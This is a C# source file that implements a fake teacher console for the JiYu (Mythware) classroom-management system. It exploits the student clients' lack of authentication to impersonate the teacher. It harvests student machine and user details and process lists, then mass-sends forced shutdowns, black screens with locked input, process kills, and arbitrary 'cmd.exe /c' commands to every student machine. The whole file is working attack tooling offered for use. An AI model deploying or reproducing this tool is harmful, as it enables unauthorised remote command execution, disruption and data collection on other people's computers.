using System.Net;
using System.Net.Sockets;
using JiYuKiller.Core.Protocol;

namespace JiYuKiller.Core.JiYu;

/// <summary>
/// 假教师端引擎：加入极域 V6.0 组播通道，周期广播 OONC 在线宣告，
/// 接收学生宣告(NANC/CANC)、举手(ANNO)、信息上报，维护学生花名册；
/// 通过 JiYuPacket 构建的 DMOC/COMD/MESS 包批量下发命令（学生端无鉴权）。
/// </summary>
public class FakeTeacherServer : IDisposable
{
    public const int ListenPort = 4705;                 // 主通道
    public const int ListenSessionPort = 5512;          // 会话通道（频道 1）
    public static readonly IPAddress McastMain = JiYuPacket.MulticastMain;

    private readonly UdpClient _main;
    private readonly UdpClient _session;
    private readonly CancellationTokenSource _cts = new();
    private Task? _loop;

    private string _teacherIp = "";

    /// <summary>本机第一个非回环 IPv4（无则 127.0.0.1）。用于「教师 IP 未填」时兜底，避免 IpBytes("") 抛 FormatException。</summary>
    public static string DefaultLocalIp()
    {
        try
        {
            foreach (var ip in GetLocalIPv4s())
                if (!IPAddress.IsLoopback(ip)) return ip.ToString();
        }
        catch { }
        return IPAddress.Loopback.ToString();
    }

    /// <summary>教师机 IP（写入 DMOC/MESS 包的「教师 IP」字段）。未显式设置时自动取本机局域网 IP ——
    /// 学生机实测：Host 的 jiyu/jiyu-black 用 new FakeTeacherServer() 未设 TeacherIp，BuildMessage 直接抛
    /// FormatException 崩溃（The input string '' was not in a correct format）。</summary>
    public string TeacherIp
    {
        get => string.IsNullOrWhiteSpace(_teacherIp) ? DefaultLocalIp() : _teacherIp;
        set => _teacherIp = (value ?? "").Trim();
    }

    /// <summary>用户显式配置的教师 IP（可能为空）；花名册过滤只按它判断，不把自动兜底值当成「自己」。 </summary>
    public string ConfiguredTeacherIp => _teacherIp;
    public int Channel { get; } = 1;
    public string SessionMcast => $"225.2.{Channel + 1}.1";

    /// <summary>已发现的学生：IP → 上报信息。</summary>
    public Dictionary<string, StudentRecord> Students { get; } = new();

    /// <summary>事件：学生宣告上线（NANC/CANC/ANNO/上报）。</summary>
    public event Action<string, string>? OnDiscovery;
    /// <summary>事件：原始包日志（调试）。</summary>
    public event Action<string>? OnLog;

    public FakeTeacherServer()
    {
        _main = new UdpClient(AddressFamily.InterNetwork);
        _session = new UdpClient(AddressFamily.InterNetwork);
        _main.Client.SetSocketOption(SocketOptionLevel.Socket, SocketOptionName.ReuseAddress, true);
        _session.Client.SetSocketOption(SocketOptionLevel.Socket, SocketOptionName.ReuseAddress, true);
    }

    /// <summary>绑定 4705/5512 并加入组播，开始接收循环。</summary>
    public void Start()
    {
        if (_loop != null) return;
        _main.Client.Bind(new IPEndPoint(IPAddress.Any, ListenPort));
        _session.Client.Bind(new IPEndPoint(IPAddress.Any, ListenSessionPort));
        JoinMulticast(_main, McastMain);
        JoinMulticast(_session, IPAddress.Parse(SessionMcast));
        _loop = Task.Run(ReceiveLoop);
        Log($"假教师端启动：UDP {ListenPort}/{ListenSessionPort}，组播 {McastMain}/{SessionMcast}");
    }

    private static void JoinMulticast(UdpClient client, IPAddress mcast)
    {
        client.JoinMulticastGroup(mcast);
        // 多网卡场景：加入所有 UP 网卡所在组
        foreach (var local in GetLocalIPv4s())
        {
            try { client.Client.SetSocketOption(SocketOptionLevel.IP, SocketOptionName.AddMembership, new MulticastOption(mcast, local)); } catch { }
        }
    }

    public static List<IPAddress> GetLocalIPv4s()
    {
        var list = new List<IPAddress>();
        foreach (var ip in Dns.GetHostAddresses(Dns.GetHostName()))
            if (ip.AddressFamily == AddressFamily.InterNetwork) list.Add(ip);
        return list;
    }

    private async Task ReceiveLoop()
    {
        var t1 = Task.Run(() => RecvOne(_main, "主通道"));
        var t2 = Task.Run(() => RecvOne(_session, "会话通道"));
        await Task.WhenAll(t1, t2);
    }

    private async Task RecvOne(UdpClient client, string name)
    {
        while (!_cts.IsCancellationRequested)
        {
            try
            {
                var r = await client.ReceiveAsync(_cts.Token);
                Handle(r, client);
            }
            catch (OperationCanceledException) { break; }
            catch (ObjectDisposedException) { break; }
            catch (Exception ex) { Log($"接收异常({name}): {ex.Message}"); }
        }
    }

    private void Handle(UdpReceiveResult r, UdpClient source)
    {
        var pkt = r.Buffer;
        uint magic = JiYuPacket.PeekMagic(pkt);
        string fromIp = r.RemoteEndPoint.Address.ToString();
        switch (magic)
        {
            case 0x434E414E:  // "NANC" 学生上线宣告（'N','A','N','C' 小端）
            case 0x434E4143:  // "CANC"
            case 0x41434F4C:  // "LOCA" 学生宣告常见变体
            case 0x434E4F4F:  // "OONC" 其他教师
                Register(fromIp, $"宣告 0x{magic:X8}");
                Log($"[{fromIp}] 宣告 0x{magic:X8} ({pkt.Length}B)");
                break;
            case 0x4F4E4E41:  // "ANNO" 举手
                Register(fromIp, "举手");
                Log($"[{fromIp}] 举手 {pkt.Length}B");
                break;
            case 0x5353454D:  // "MESS" 回复/状态：头 [magic][sender_id][rcpt_count][接收者…]，payload 里 category@+8、subtype@+12
                if (pkt.Length > 16)
                {
                    int rcpt = BitConverter.ToInt32(pkt, 8);
                    int hdr = 12 + 4 * Math.Clamp(rcpt, 0, 64);
                    if (pkt.Length > hdr + 16)
                    {
                        uint cat = BitConverter.ToUInt32(pkt, hdr + 8);
                        uint subtype = BitConverter.ToUInt32(pkt, hdr + 12);
                        if (cat == 0x800000)
                        {
                            switch (subtype)
                            {
                                case 5:  // 系统信息（teacher_sim _parse_student_info:1766-1792）
                                    var info = JiYuPacket.ParseStudentInfo(pkt);
                                    Register(fromIp, $"信息上报: {info.comp} {info.user} {info.os} MAC={info.mac} {info.mem}");
                                    if (Students.TryGetValue(fromIp, out var rec))
                                    {
                                        rec.ComputerName = info.comp; rec.UserName = info.user;
                                        rec.OsName = info.os; rec.Mac = info.mac; rec.Cpu = info.cpu; rec.Mem = info.mem;
                                    }
                                    Log($"[{fromIp}] 信息上报 comp={info.comp} user={info.user} mac={info.mac}");
                                    break;
                                case 6:  // 窗口/应用程序列表（分片）
                                    HandleListChunk(JiYuPacket.ParseWindowList(pkt), fromIp, "窗口", rec => rec.Windows);
                                    break;
                                case 7:  // 进程列表（分片）
                                    HandleListChunk(JiYuPacket.ParseProcessList(pkt), fromIp, "进程", rec => rec.Processes);
                                    break;
                                default:
                                    Register(fromIp, "MESS 回复");
                                    break;
                            }
                        }
                        else
                        {
                            Register(fromIp, "MESS 回复");
                        }
                    }
                }
                break;
            default:
                Log($"[{fromIp}] 未知包 0x{magic:X8} ({pkt.Length}B)");
                break;
        }
    }

    private void Register(string ip, string why)
    {
        if ((_teacherIp.Length > 0 && ip == _teacherIp) || ip == "0.0.0.0") return;
        if (!Students.TryGetValue(ip, out var rec))
        {
            rec = new StudentRecord { Ip = ip, FirstSeen = DateTime.Now };
            Students[ip] = rec;
        }
        rec.LastSeen = DateTime.Now;
        rec.LastEvent = why;
        OnDiscovery?.Invoke(ip, why);
    }

    /// <summary>窗口/进程列表分片落账：chunk_flag==1（首片）清空重填，续片按 id 去重追加。
    /// 对应 teacher_sim .py handle_mess:2238-2247 的 (id,name) 去重（本实现按任务要求只按 id 去重）。</summary>
    private void HandleListChunk((bool firstChunk, List<(uint Id, string Name)> entries) chunk, string fromIp, string kind, Func<StudentRecord, List<(uint Id, string Name)>> store)
    {
        if (Students.TryGetValue(fromIp, out var rec))
        {
            var list = store(rec);
            if (chunk.firstChunk) list.Clear();
            foreach (var e in chunk.entries)
                if (!list.Any(x => x.Id == e.Id)) list.Add(e);
            Log($"[{fromIp}] {kind}列表{(chunk.firstChunk ? "首片" : "续片")} +{chunk.entries.Count}，累计 {list.Count}");
        }
        else
        {
            Log($"[{fromIp}] {kind}列表{(chunk.firstChunk ? "首片" : "续片")} +{chunk.entries.Count}（未登记学生，忽略）");
        }
    }

    /// <summary>周期 OONC 教师在线宣告（组播+本网段广播）。</summary>
    public async Task AnnounceAsync(uint seq, CancellationToken ct)
    {
        var pkt = JiYuPacket.BuildOonc(seq);
        while (!ct.IsCancellationRequested)
        {
            try
            {
                _main.Send(pkt, pkt.Length, new IPEndPoint(McastMain, ListenPort));
                _main.Send(pkt, pkt.Length, new IPEndPoint(IPAddress.Broadcast, ListenPort));
                _session.Send(pkt, pkt.Length, new IPEndPoint(IPAddress.Parse(SessionMcast), ListenSessionPort));
            }
            catch (Exception ex) { Log($"宣告失败: {ex.Message}"); }
            await Task.Delay(1500, ct);
        }
    }

    /// <summary>向单台学生机发命令（COMD 事务，默认强制无提示）。</summary>
    public void SendCommand(string studentIp, uint cmdId, string arg = "", bool force = true)
        => SendRaw(JiYuPacket.BuildAppCmdPacket(cmdId, arg, force), studentIp);

    /// <summary>发送原始 UDP 报文；返回是否已交给套接字（不代表对端执行成功）。</summary>
    public bool SendRaw(byte[] packet, string studentIp)
    {
        try
        {
            _main.Send(packet, packet.Length, studentIp, ListenPort);
            Log($"[→{studentIp}] {packet.Length}B cmd");
            return true;
        }
        catch (Exception ex) { Log($"[→{studentIp}] 发送失败: {ex.Message}"); return false; }
    }

    /// <summary>批量发命令（学生列表）。</summary>
    public void SendCommandBulk(IEnumerable<string> studentIps, uint cmdId, string arg = "", bool force = true)
    {
        var pkt = JiYuPacket.BuildAppCmdPacket(cmdId, arg, force);
        foreach (var ip in studentIps) SendRaw(pkt, ip);
    }

    /// <summary>向所有已知学生请求信息上报（会话端口）。</summary>
    public void RequestStudentInfo(IEnumerable<string> studentIps) => SendMessRequest(JiYuPacket.ReportAll, studentIps);

    /// <summary>请求窗口/应用程序列表（MESS rtype=1 → subtype 6 分片回复）。</summary>
    public void RequestWindows(IEnumerable<string> studentIps) => SendMessRequest(JiYuPacket.ReportWindows, studentIps);

    /// <summary>请求进程列表（MESS rtype=2 → subtype 7 分片回复）。</summary>
    public void RequestProcesses(IEnumerable<string> studentIps) => SendMessRequest(JiYuPacket.ReportProcesses, studentIps);

    private void SendMessRequest(uint rtype, IEnumerable<string> studentIps)
    {
        foreach (var ip in studentIps)
        {
            var pkt = JiYuPacket.BuildMessRequest(rtype, ip, Channel); // 收件人=学生 IP
            try { _session.Send(pkt, pkt.Length, ip, ListenSessionPort); }
            catch (Exception ex) { Log($"[→{ip}] 信息请求失败: {ex.Message}"); }
        }
    }

    /// <summary>按 pid 结束进程 / 按 hwnd 关闭窗口（fire-and-forget，无确认包）。</summary>
    public void KillProcess(string studentIp, uint pid, bool force = true) =>
        SendMessRaw(JiYuPacket.BuildKillRequest(pid, 0, force, studentIp), studentIp);

    public void CloseWindow(string studentIp, uint hwnd, bool force = false) =>
        SendMessRaw(JiYuPacket.BuildKillRequest(0, hwnd, force, studentIp), studentIp);

    private void SendMessRaw(byte[] pkt, string studentIp)
    {
        try { _session.Send(pkt, pkt.Length, studentIp, ListenSessionPort); Log($"[→{studentIp}] {pkt.Length}B mess"); }
        catch (Exception ex) { Log($"[→{studentIp}] 发送失败: {ex.Message}"); }
    }

    /// <summary>MESS 黑屏/恢复（发到会话端口）。</summary>
    public void BlackScreen(string studentIp, bool start, bool lockInput = true, int timeoutSec = 10)
    {
        var pkt = JiYuPacket.BuildBlackScreen(TeacherIp, Channel, start, lockInput, timeoutSec);
        try { _session.Send(pkt, pkt.Length, studentIp, ListenSessionPort); }
        catch (Exception ex) { Log($"[→{studentIp}] 黑屏失败: {ex.Message}"); }
    }

    public void BlackScreenBulk(IEnumerable<string> studentIps, bool start)
    {
        var pkt = JiYuPacket.BuildBlackScreen(TeacherIp, Channel, start);
        foreach (var ip in studentIps)
        {
            try { _session.Send(pkt, pkt.Length, ip, ListenSessionPort); }
            catch (Exception ex) { Log($"[→{ip}] 黑屏失败: {ex.Message}"); }
        }
    }

    /// <summary>DMOC 大包命令（关机/重启/远程运行/发消息），学生端 :4705。</summary>
    public void SendDmoc(string studentIp, byte[] dmocPacket)
        => SendRaw(dmocPacket, studentIp);

    public int SendDmocBulk(IEnumerable<string> studentIps, byte[] dmocPacket)
    {
        int sent = 0;
        foreach (var ip in studentIps) if (SendRaw(dmocPacket, ip)) sent++;
        return sent;
    }

    // ---- v3.6.0：假教师端的高层 DMOC 指令 -------------------------------------------------
    // 与 DademainTools 的参考路径保持一致：这三种能力走 DMOC 直发模板到学生 UDP 4705，
    // 不使用 COMD 事务封装。学生端实际是否执行还取决于其版本、状态、强制策略与退避节流。

    private string CommandTeacherIp()
    {
        var ip = TeacherIp;
        if (!JiYuTargetList.TryIPv4(ip, out _))
            throw new FormatException($"伪装教师 IP「{ip}」不是有效的 IPv4 地址，请先在上方填写或嗅探教师机 IP。");
        return ip;
    }

    private static List<string> CleanTargets(IEnumerable<string> studentIps)
        => studentIps.Where(x => !string.IsNullOrWhiteSpace(x)).Select(x => x.Trim()).Distinct(StringComparer.Ordinal).ToList();

    // JiYuPacket 的 UTF-16 字段是定长并保留结尾 NUL；超长会被静默截断，因此假教师入口显式拒绝。
    private static void RequireUtf16Fits(string value, int fieldBytes, string what)
    {
        if (value.IndexOf('\0') >= 0) throw new ArgumentException($"{what}不能包含 NUL 字符");
        int maxBytes = fieldBytes - 2;
        if (System.Text.Encoding.Unicode.GetByteCount(value) > maxBytes)
            throw new ArgumentException($"{what}过长：当前约 {System.Text.Encoding.Unicode.GetByteCount(value) / 2} 字符，此模板最多 {maxBytes / 2} 个 UTF-16 字符（中文与英文均按字符计）");
    }

    public static byte[] BuildPowerForFakeTeacher(string teacherIp, uint cmdId, uint countdownSeconds = 5, string message = "", bool force = true)
    {
        if (cmdId != JiYuPacket.CmdShutdown && cmdId != JiYuPacket.CmdRestart)
            throw new ArgumentOutOfRangeException(nameof(cmdId), "仅支持关机(0x14)或重启(0x13)");
        if (!JiYuTargetList.TryIPv4(teacherIp, out _)) throw new FormatException("伪装教师 IP 不是有效的 IPv4 地址");
        RequireUtf16Fits(message ?? "", 514, "电源提示消息");
        return JiYuPacket.BuildPower(cmdId, teacherIp, countdownSeconds, message, force);
    }

    public static byte[] BuildRemoteCommandForFakeTeacher(string teacherIp, string commandLine)
    {
        if (string.IsNullOrWhiteSpace(commandLine)) throw new ArgumentException("命令不能为空", nameof(commandLine));
        if (!JiYuTargetList.TryIPv4(teacherIp, out _)) throw new FormatException("伪装教师 IP 不是有效的 IPv4 地址");
        var args = "/c " + commandLine;
        RequireUtf16Fits(args, 320, "远程命令行（含 /c 前缀）");
        return JiYuPacket.BuildRemoteRun(teacherIp, @"C:\Windows\system32\cmd.exe", args);
    }

    public static byte[] BuildMessageForFakeTeacher(string teacherIp, string text)
    {
        if (string.IsNullOrEmpty(text)) throw new ArgumentException("消息不能为空", nameof(text));
        if (!JiYuTargetList.TryIPv4(teacherIp, out _)) throw new FormatException("伪装教师 IP 不是有效的 IPv4 地址");
        RequireUtf16Fits(text, 898, "仿真消息正文");
        return JiYuPacket.BuildMessage(teacherIp, text);
    }

    /// <summary>关机/重启：DMOC BuildPower（cmdId 0x14 / 0x13，默认强制、倒计时 5 秒）。</summary>
    public int SendPowerBulk(IEnumerable<string> studentIps, uint cmdId, uint countdownSeconds = 5, string message = "", bool force = true)
    {
        var ips = CleanTargets(studentIps);
        var pkt = BuildPowerForFakeTeacher(CommandTeacherIp(), cmdId, countdownSeconds, message, force);
        Log($"[DMOC] 电源命令 cmdId=0x{cmdId:X}{(force ? "|强制" : "")} 倒计时={countdownSeconds}s 报文={pkt.Length}B 目标={ips.Count} 台");
        return SendDmocBulk(ips, pkt);
    }

    /// <summary>
    /// 远程命令：DMOC BuildRemoteRun（cmdId 0x0F，CreateProcess 风格的原生模板）。
    /// 命令行交给 cmd.exe /c；无回显，同一学生有执行节流（参考 20 秒）。返回成功交出的报文数。
    /// </summary>
    public int SendRemoteCommandBulk(IEnumerable<string> studentIps, string commandLine)
    {
        var ips = CleanTargets(studentIps);
        const string cmdExe = @"C:\Windows\system32\cmd.exe";
        var pkt = BuildRemoteCommandForFakeTeacher(CommandTeacherIp(), commandLine);
        Log($"[DMOC] 远程命令 cmdId=0x{JiYuPacket.CmdRemoteRun:X} 执行器={cmdExe} /c 报文={pkt.Length}B 目标={ips.Count} 台");
        return SendDmocBulk(ips, pkt);
    }

    /// <summary>极域仿真课堂消息（教师消息弹窗）：DMOC BuildMessage（category 0x800，cmdId 0x05）。</summary>
    public int SendMessageBulk(IEnumerable<string> studentIps, string text)
    {
        var ips = CleanTargets(studentIps);
        var pkt = BuildMessageForFakeTeacher(CommandTeacherIp(), text);
        Log($"[DMOC] 仿真消息 cmdId=0x{JiYuPacket.CmdRename:X} 文本={text.Length} 字 报文={pkt.Length}B 目标={ips.Count} 台");
        return SendDmocBulk(ips, pkt);
    }

    /// <summary>MCMD 远控事务：通知学生以 mode 模式把输入流转到 (studentIp, highPort)。</summary>
    public void SendMcmd(string studentIp, uint mode, ushort studentHighPort)
        => SendRaw(JiYuPacket.BuildMcmdPacket(mode, studentIp, studentHighPort), studentIp);

    public void Log(string msg) => OnLog?.Invoke(msg);

    private bool _disposed;

    public void Dispose()
    {
        if (_disposed) return;
        _disposed = true;
        try { _cts.Cancel(); } catch { }
        try { _main.Dispose(); } catch { }
        try { _session.Dispose(); } catch { }
        try { _cts.Dispose(); } catch { }
    }
}

public class StudentRecord
{
    public string Ip = "";
    public DateTime FirstSeen;
    public DateTime LastSeen;
    public string LastEvent = "";
    public string ComputerName = "";
    public string UserName = "";
    public string OsName = "";
    public string Mac = "";
    public string Cpu = "";
    public string Mem = "";
    /// <summary>窗口/应用程序列表（MESS type 6，hwnd+标题，分片累计）。</summary>
    public List<(uint Id, string Name)> Windows = new();
    /// <summary>进程列表（MESS type 7，pid+exe 名，分片累计）。</summary>
    public List<(uint Id, string Name)> Processes = new();
    public bool IsTeacher => LastEvent.Contains("教师", StringComparison.Ordinal);
}
